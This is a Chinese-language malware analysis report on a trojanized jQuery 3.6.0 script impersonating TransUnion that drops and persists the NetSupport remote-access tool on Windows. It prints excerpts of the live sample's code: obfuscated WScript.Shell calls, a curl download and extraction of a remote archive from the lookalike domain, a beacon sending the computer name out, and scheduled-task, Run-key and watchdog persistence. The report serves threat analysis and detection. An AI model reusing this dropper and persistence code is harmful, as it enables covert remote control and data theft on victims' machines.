# [sample] Windows 2026-10 木马化 jQuery 3.6.0 脚本冒充征信机构 TransUnion 拉取并持久化 NetSupport 远控实样

* **攻击类型**：高危权限诱导 · 商业远程监控与管理（RMM）工具滥用（整库木马化开源 JS 库伪装 + 仿冒征信机构域名分发 + 多重看门狗持久化部署）
* **活跃时间与地区**：2026-10-23（MalwareBazaar 首次捕获） · 仿冒国际征信机构 TransUnion 品牌域名 · 原文未披露具体受害国家、发案数、感染量或涉案金额
* **涉事软件与样本**：原始脚本名 `stage2.js`（`9,460` 字节，伪装为 `jQuery JavaScript Library v3.6.0`） · 仿冒征信下载及回连域 `download[.]transunionbiba[.]lat`（`package[.]tar[.]gz`、`document.pdf`、`track?id=fba303c8`） · 落地伪装目录 `%APPDATA%\DriverWebUpdate`、`%LOCALAPPDATA%\Microsoft\Edge\ComponentUpdate`、`%LOCALAPPDATA%\Microsoft\EdgeUpdate\runtime`、`%LOCALAPPDATA%\Microsoft\EdgeUpdate\backup` · 伪装进程与持久化名 `updaterdriveon.exe`、`msedgewebview.exe`、`EdgeUpdate.vbs`、`MicrosoftEdgeWebView.lnk`、计划任务 `MicrosoftEdgeUpdate_6a8d5edb`、注册表键 `MicrosoftEdgeSpellCheck` · 关联远控家族 `NetSupport`（文件列表命中 `client32.ini`、`HTCTL32.DLL`、`NSM.ini`、`NSM.LIC`、`pcicapi.dll`、`PCICHEK.DLL`、`PCICL32.DLL`、`remcmdstub.exe`、`TCCTL32.DLL`、`nskbfltr.inf`） · SHA-256 `1d40d231fcc6ad7c005a049c6f0d38d494ca0551ddc15d211c5d30f8d4bd27aa` · 本地样本总库路径：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/raw_archives/NetSupport-TrojanizedJQuery-JS_1d40d231fcc6_1d40d231fcc6ad7c005a049c6f0d38d494ca0551ddc15d211c5d30f8d4bd27aa.zip`、`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/payloads/NetSupport-TrojanizedJQuery-JS_1d40d231fcc6ad7c.js`（归档副本：`corpus/samples/unpacked/1d40d231fcc6ad7c/1d40d231fcc6ad7c005a049c6f0d38d494ca0551ddc15d211c5d30f8d4bd27aa.js`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（仿冒征信报告或 ClickFix 入口引导）

* **行为序列与强迫交互**：
  1. 攻击者注册仿冒全球三大征信机构之一 TransUnion 的域名 `download[.]transunionbiba[.]lat`，围绕假征信报告下载或 ClickFix 交互场景诱导受害者执行二阶段脚本 `stage2.js`。
  2. 为规避静态检测与代码相似度分析，攻击者将 `stage2.js` 头部包装为正版开源前端库 `/*! jQuery JavaScript Library v3.6.0 | https://jquery.com/ | MIT license */` 的标准结构，在内部暗藏 `_internalCacheInit` 恶意逻辑并在文末通过单行钩子调用后静默退出。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段前端页面或带外沟通的具体话术。

![阶段 1 实景（同行为序列系统/机制真实参照）：带外核验/远程协助引导受害者在 Windows 端配合交互的入口参照（画面实景：Windows Quick Assist 窗口标题 Get help，说明“Let someone you trust view your screen or take control of your PC”，含 Security code from assistant 标签、Enter code 输入框与灰色 Submit 按钮）](../../assets/samples/windows/ref_lab_win_remote_assist_step1_code.png)

#### 阶段 2：诱饵 PDF 掩护与远程归档拉取

* **行为序列与强迫交互**：
  1. Windows 脚本宿主（WSH）执行 `stage2.js` 后，先检查 `%LOCALAPPDATA%\Microsoft\EdgeUpdate\runtime\watchdog.vbs` 是否已存在；若未感染，则向 `https://download[.]transunionbiba[.]lat/track?id=fba303c8&stage=stage2:running` 上报运行状态。
  2. 脚本随即调用 `rundll32 url.dll,FileProtocolHandler https://download[.]transunionbiba[.]lat/assets/docs/document.pdf` 在前台打开诱饵文档页面，同时在 `%TEMP%` 下生成临时批处理 `dl_<rnd>.bat`，静默调用 `curl.exe` 下载 `https://download[.]transunionbiba[.]lat/assets/pkg/package.tar.gz` 并使用 `tar -xzf` 解压至 `%APPDATA%\DriverWebUpdate`，随后自删除临时压缩包与批处理。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术；脚本仅向前端展示名为 `document.pdf` 的文档 URL 掩护。

#### 阶段 3：多重目录冗余、看门狗持久化与权限放行

* **行为序列与强迫交互**：
  1. 载荷解压后，脚本将其同步备份至 `%LOCALAPPDATA%\Microsoft\Edge\ComponentUpdate` 与隐藏属性目录 `%LOCALAPPDATA%\Microsoft\EdgeUpdate\backup`，并生成 `handler.bat` 自愈守护脚本——检查 `msedgewebview.exe`、`client32.ini`、`HTCTL32.DLL`、`NSM.ini`、`NSM.LIC`、`remcmdstub.exe`、`TCCTL32.DLL` 等 13 个 NetSupport 组件文件完整性，若缺失则自动从备份目录回补并拉起主程序 `updaterdriveon.exe`。
  2. 脚本同时植入 4 重持久化机制：向启动目录写入 `EdgeUpdate.vbs` 与 `MicrosoftEdgeWebView.lnk`、创建每 7 分钟触发一次的计划任务 `MicrosoftEdgeUpdate_6a8d5edb`、写入注册表自启动项 `HKCU\...\Run\MicrosoftEdgeSpellCheck`，并后台死循环运行 `watchdog.vbs` 每 60 秒唤醒 `handler.bat`。
  3. 在商业 RMM 滥用序列中，若部署或后续提权涉及合法商业签名组件弹窗，Windows 安全桌面 UAC 将提示已验证发布者确认框诱导用户点击放行。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

![阶段 3 实景（同行为序列系统/机制真实参照）：Windows 11 安全桌面 User Account Control (UAC) 合法签名发布者确认弹窗参照，蓝色标题栏询问「Do you want to allow this app to make changes to your device?」，显示 Verified publisher 及 Yes / No 按钮](../../assets/samples/windows/ref_official_win11_uac_signed_consent.png)

#### 阶段 4：状态回传与商业 RMM 长期控机

* **行为序列与强迫交互**：
  1. 完成持久化配置后，脚本拼接 `%COMPUTERNAME%` 向 `https://download[.]transunionbiba[.]lat/track?id=fba303c8&stage=persist:ok&pcname=<COMPUTERNAME>` 回传上线信标，并删除 `stage2.js` 自身以抹除落地痕迹。
  2. 驻留的 `NetSupport`（伪装为 `updaterdriveon.exe` / `msedgewebview.exe`）持续在后台运行，向攻击者提供桌面监控、文件传输与远程命令执行能力。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

![阶段 4 实景（同行为序列商业 RMM 远程运维接管控制台机制参照，非 NetSupport 专属面板）：SimpleHelp 远程支持技师控制台，左侧 Machines 设备树列出设备分组，中部显示会话详情与 Remote Support、Screen Sharing、File Transfer 等操作工具栏，底部为 CPU 55%、内存 89% 状态条](../../assets/samples/windows/official_rmm_simplehelp_ui.png)

---

### 真实样本静态逆向与代码对抗特征

* **木马化 jQuery 头部伪装与恶意逻辑关键片段**（摘自实样 `1d40d231fcc6ad7c...js` 第 1–53 行与第 114–117 行）：

```javascript
/*! jQuery JavaScript Library v3.6.0 | https://jquery.com/ | MIT license */
(function(global, factory) {
    ...
})(typeof window !== "undefined" ? window : this, function(window, noGlobal) {
    ...
    var _internalCacheInit = function() {
        try {
            var s="WScr"+"ipt."+"Shell";var sh=new ActiveXObject(s);
            var f="Scriptin"+"g.FileSy"+"stemObject";var fs=new ActiveXObject(f);
            var chk=sh.ExpandEnvironmentStrings('%LOCALAPPDATA%')+'\\Microsoft\\EdgeUpdate\\runtime\\watchdog.vbs';
            if(fs.FileExists(chk)){WScript.Quit(0);}
            ...
            sh.Run("rundll32 url"+".dll,FilePro"+"tocolHandler"+' '+"https://download.tra"+"nsunionbiba.lat/asse"+"ts/docs/document.pdf",0,false);
            ...
            var archUrl='https://download.transunionbiba.lat/assets/pkg/package.tar.gz';
            ...
            bat+='curl.exe -sL "'+archUrl+'" -o "'+archPath+'"\r\n';
            bat+='tar -xzf "'+archPath+'" -C "'+primaryDir+'"\r\n';
```

* **看门狗自愈校验与多维持久化关键片段**（第 58–105 行）：

```javascript
            hb+='if exist "%APPDATA%\\DriverWebUpdate\\client32.ini" set /a cnt+=1\r\n';
            hb+='if exist "%APPDATA%\\DriverWebUpdate\\NSM.LIC" set /a cnt+=1\r\n';
            hb+='if exist "%APPDATA%\\DriverWebUpdate\\remcmdstub.exe" set /a cnt+=1\r\n';
            hb+='if %cnt% LSS 13 if exist "'+backupDir+'\\updaterdriveon.exe" (xcopy "'+backupDir+'" "%APPDATA%\\DriverWebUpdate\\" /E/I/Y/Q>NUL 2>&1)\r\n';
            ...
            sh.Run('cmd /c schtasks /Create /TN MicrosoftEdgeUpdate_6a8d5edb /TR "wscript.exe \"'+handlerDir+'\\launcher.vbs\"" /SC MINUTE /MO 7 /F',0,true);
            try{fs.GetFolder(bkp3Dir).Attributes=2;}catch(e){}
            ...
            sh.RegWrite('HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\MicrosoftEdgeSpellCheck','wscript.exe "'+wvPath+'"','REG_SZ');
            sh.Run('wscript.exe "'+wvPath+'"',0,false);
            try{fs.DeleteFile(WScript.ScriptFullName,true);}catch(e){}
```

* **静态分析边界**：实样 `stage2.js` 完整包含了下载、备份、自愈、计划任务/启动项/注册表持久化及自删除逻辑，且 `handler.bat` 显式校验了 `client32.ini`、`NSM.ini`、`NSM.LIC`、`HTCTL32.DLL`、`TCCTL32.DLL` 等 `NetSupport` 特征文件名；`package.tar.gz` 二进制实体需由远端归档获取。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [jQuery 官方网站（样本头部伪装引用的开源库官方源）](https://jquery.com)
  * 关联站内事件档案：`[APT] MuddyWater 劫持机构邮箱诱装Atera-SimpleHelp合法RMM远控`
* **真实下载样本**：
  * 样本来源：`MalwareBazaar` 实时捕获样本（`2026-10-23`，情报标签 `download-transunionbiba-lat, js, NetSupport`）
  * 完整 SHA-256：`1d40d231fcc6ad7c005a049c6f0d38d494ca0551ddc15d211c5d30f8d4bd27aa`
  * 本地 `样本总库_All_Samples` 路径：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/raw_archives/NetSupport-TrojanizedJQuery-JS_1d40d231fcc6_1d40d231fcc6ad7c005a049c6f0d38d494ca0551ddc15d211c5d30f8d4bd27aa.zip`、`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/payloads/NetSupport-TrojanizedJQuery-JS_1d40d231fcc6ad7c.js`
  * 归档副本路径：`corpus/samples/unpacked/1d40d231fcc6ad7c/1d40d231fcc6ad7c005a049c6f0d38d494ca0551ddc15d211c5d30f8d4bd27aa.js`、`corpus/samples/raw/1d40d231fcc6ad7c/1d40d231fcc6ad7c005a049c6f0d38d494ca0551ddc15d211c5d30f8d4bd27aa.zip`
